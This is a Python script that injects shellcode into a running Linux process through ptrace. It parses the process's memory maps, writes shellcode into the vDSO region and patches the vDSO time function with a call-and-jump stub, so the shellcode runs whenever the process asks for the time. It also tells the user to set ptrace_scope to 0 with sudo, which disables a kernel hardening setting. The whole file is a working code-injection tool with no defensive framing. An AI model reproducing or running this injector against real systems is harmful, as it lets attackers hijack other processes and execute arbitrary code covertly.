#!/usr/bin/env python3
#
# vDSO injection script
#

import ctypes
import os
import sys
from pwn import *

context.log_level = 'info'

# -------------------------------------------------------------------- #
# ptrace functions

libc = None
def loadlibc(path):
    global libc

    libc = ctypes.CDLL(path)

    # ptrace's signature
    libc.ptrace.argtypes = [
        ctypes.c_uint64,
        ctypes.c_uint64,
        ctypes.c_void_p,
        ctypes.c_void_p,
    ]
    libc.ptrace.restype = ctypes.c_uint64


class UserRegsStruct(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_ulonglong),
        ("r14", ctypes.c_ulonglong),
        ("r13", ctypes.c_ulonglong),
        ("r12", ctypes.c_ulonglong),
        ("rbp", ctypes.c_ulonglong),
        ("rbx", ctypes.c_ulonglong),
        ("r11", ctypes.c_ulonglong),
        ("r10", ctypes.c_ulonglong),
        ("r9", ctypes.c_ulonglong),
        ("r8", ctypes.c_ulonglong),
        ("rax", ctypes.c_ulonglong),
        ("rcx", ctypes.c_ulonglong),
        ("rdx", ctypes.c_ulonglong),
        ("rsi", ctypes.c_ulonglong),
        ("rdi", ctypes.c_ulonglong),
        ("orig_rax", ctypes.c_ulonglong),
        ("rip", ctypes.c_ulonglong),
        ("cs", ctypes.c_ulonglong),
        ("eflags", ctypes.c_ulonglong),
        ("rsp", ctypes.c_ulonglong),
        ("ss", ctypes.c_ulonglong),
        ("fs_base", ctypes.c_ulonglong),
        ("gs_base", ctypes.c_ulonglong),
        ("ds", ctypes.c_ulonglong),
        ("es", ctypes.c_ulonglong),
        ("fs", ctypes.c_ulonglong),
        ("gs", ctypes.c_ulonglong),
    ]

def ptrace_attach(pid):
    result = libc.ptrace(16, pid, 0, 0)  # PTRACE_ATTACH = 16
    if result != 0:
        print(f"Failed to attach to process {pid}")
        sys.exit(1)
    return result

def ptrace_detach(pid):
    return libc.ptrace(17, pid, 0, 0)  # PTRACE_DETACH = 17

def ptrace_peektext(pid, addr):
    return libc.ptrace(1, pid, addr, 0)  # PTRACE_PEEKTEXT = 1

def ptrace_poketext(pid, addr, value):
    return libc.ptrace(4, pid, addr, value)  # PTRACE_POKETEXT = 4

# Helper functions
def attach(pid):
    print(f"Attaching to process {pid}...")
    ptrace_attach(pid)
    os.waitpid(pid, 0)
    print(f"Successfully attached to process {pid}")

def wrmem(pid, addr, dat):
    print(f"Writing {len(dat)} bytes to address {hex(addr)}")
    
    # Pad data to be a multiple of 8 bytes
    remainder = len(dat) % 8
    if remainder != 0:
        dat += b'\x00' * (8 - remainder)
    
    for i in range(0, len(dat), 8):
        chunk = dat[i:i+8].ljust(8, b'\x00')
        value = u64(chunk)
        ptrace_poketext(pid, addr+i, value)

def rdmem(pid, addr, length):
    r = b''
    for i in range(0, length, 8):
        v = ptrace_peektext(pid, addr+i)  # Changed from poketext to peektext
        r += p64(v)
    return r

# -------------------------------------------------------------------- #
# /proc/ mapping functions

def getmaps(pid):
    maps_path = f'/proc/{pid}/maps'
    print(f"Reading memory maps from {maps_path}...")
    try:
        with open(maps_path) as fp:
            dat = fp.read()
    except FileNotFoundError:
        print(f"Error: Process {pid} not found or no permission to access maps")
        sys.exit(1)

    r = []
    for ln in [e for e in dat.split('\n') if e]:
        s = [e for e in ln.split(' ') if e]
        
        # Process the mapping entry
        entry = {
            'addr': s[0],
            'from': int(s[0].split('-')[0], 16),
            'to': int(s[0].split('-')[1], 16),
            'perms': s[1],
            'offset': int(s[2], 16),
            'dev': s[3],
            'devmaj': int(s[3].split(':')[0], 16),
            'devmin': int(s[3].split(':')[1], 16),
            'inode': int(s[4]),
            'path': None if 5 == len(s) else s[5],
        }
        r.append(entry)
        
        # Print special segments of interest
        if entry['path'] and ('[vdso]' in entry['path'] or '[vvar]' in entry['path']):
            print(f"Found {entry['path']}: {entry['addr']} {entry['perms']}")

    return r

def findlibc(maps):
    libc_maps = [m for m in maps if m['path'] and '/libc' in m['path']]
    if not libc_maps:
        print("Error: Could not find libc in process memory maps")
        sys.exit(1)
    return libc_maps[0]

def findvdso(maps):
    vdso_maps = [m for m in maps if m['path'] and '[vdso]' == m['path']]
    if not vdso_maps:
        print("Error: Could not find vDSO in process memory maps")
        sys.exit(1)
    return vdso_maps[0]

def findvvar(maps):
    vvar_maps = [m for m in maps if m['path'] and '[vvar]' == m['path']]
    if not vvar_maps:
        print("Error: Could not find vvar in process memory maps")
        sys.exit(1)
    return vvar_maps[0]

# -------------------------------------------------------------------- #
# Main function

def rdmap(pid, mp):
    return rdmem(pid, mp['from'], mp['to']-mp['from'])

def find_vdso_time_symbol(elf):
    # Try different known names for the time function in vDSO
    possible_names = ['vdso_time', '__vdso_time', 'clock_gettime', '__vdso_clock_gettime', 'gettimeofday']
    
    for name in possible_names:
        matches = [k for k in elf.symbols if name in k]
        if matches:
            return elf.symbols[matches[0]], matches[0]
    
    # If no match found by name, use a known offset (varies by system)
    print("Warning: Could not find time function by name. Using fallback method...")
    return 0x1000, "fallback_time_func"  # Example offset

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print('usage: inject.py <shellcode.bin> <pid>', file=sys.stderr)
        sys.exit(1)

    shellcode_path = sys.argv[1]
    pid = int(sys.argv[2])

    try:
        with open(shellcode_path, 'rb') as fp:
            code = fp.read()
        print(f"Loaded shellcode ({len(code)} bytes) from {shellcode_path}")
    except FileNotFoundError:
        print(f"Error: Shellcode file {shellcode_path} not found")
        sys.exit(1)

    # Check ptrace_scope
    try:
        with open('/proc/sys/kernel/yama/ptrace_scope', 'r') as f:
            ptrace_scope = int(f.read().strip())
        if ptrace_scope != 0:
            print("Warning: ptrace_scope is not 0, injection may fail")
            print("Run 'echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope' to fix")
    except:
        print("Warning: Could not check ptrace_scope setting")

    # Get process maps
    maps = getmaps(pid)
    
    # Find libc and load it
    libc_map = findlibc(maps)
    print(f"Found libc at {libc_map['path']}")
    loadlibc(libc_map['path'])

    # Find vDSO and vvar
    vdso = findvdso(maps)
    vvar = findvvar(maps)

    if 'r-x' not in vdso['perms']:
        print(f"Warning: vDSO permissions ({vdso['perms']}) might prevent code execution")

    try:
        attach(pid)

        # Get the vDSO binary
        print(f"Reading vDSO content ({vdso['to'] - vdso['from']} bytes)...")
        vdsobin = rdmap(pid, vdso)
        
        # Write to temporary file for ELF parsing
        with open('vdso.elf', 'wb') as fp:
            fp.write(vdsobin)
        
        # Parse vDSO as ELF
        try:
            elf = ELF('vdso.elf')
            print("Successfully parsed vDSO as ELF")
        except Exception as e:
            print(f"Error parsing vDSO as ELF: {e}")
            sys.exit(1)

        # Try to find the time function
        try:
            # List all symbols to help debugging
            print("Available symbols in vDSO:")
            for sym in elf.symbols:
                print(f"  {sym}: {hex(elf.symbols[sym])}")
            
            # Find vdso_time or equivalent
            gtod_offset, sym_name = find_vdso_time_symbol(elf)
            gtod_addr = vdso['from'] + gtod_offset
            print(f"Found {sym_name} at offset {hex(gtod_offset)} (addr: {hex(gtod_addr)})")
        except Exception as e:
            print(f"Error finding time function: {e}")
            
            # Fallback: try to find it by looking at common offsets
            gtod_offset = 0x1000  # Example offset, would need to be determined for your system
            gtod_addr = vdso['from'] + gtod_offset
            print(f"Using fallback offset {hex(gtod_offset)} (addr: {hex(gtod_addr)})")

        # Create alternative time function (returns fixed value for demonstration)
        alt = b''
        alt += b'\x48\xb8' + p64(vvar['from'] + 0x80)  # mov rax, vvar+0x80
        alt += b'\x48\x8b\x40\x20'                     # mov rax, [rax+0x20]
        alt += b'\xc3'                                  # ret
        
        # Calculate placement addresses
        func_size = len(alt) + (8 - (len(alt) % 8))
        func_addr = vdso['to'] - func_size
        
        code_size = len(code) + (8 - (len(code) % 8))
        code_addr = func_addr - code_size
        
        print(f"Placing alternative time function at {hex(func_addr)}")
        print(f"Placing shellcode at {hex(code_addr)}")

        # Create redirection stub
        stub = b''
        stub += b'\xe8' + p32(code_addr - gtod_addr - 5)  # call shellcode
        stub += b'\xe9' + p32(func_addr - gtod_addr - 10) # jmp altfunc
        
        # Write the alternative time function
        print("Writing alternative time function...")
        wrmem(pid, func_addr, alt)
        
        # Write the shellcode
        print("Writing shellcode...")
        wrmem(pid, code_addr, code)
        
        # Write the redirection stub
        print("Writing redirection stub...")
        wrmem(pid, gtod_addr, stub)
        
        print("Injection complete!")
        
    except Exception as e:
        print(f"Error during injection: {e}")
    finally:
        print(f"Detaching from process {pid}...")
        ptrace_detach(pid)
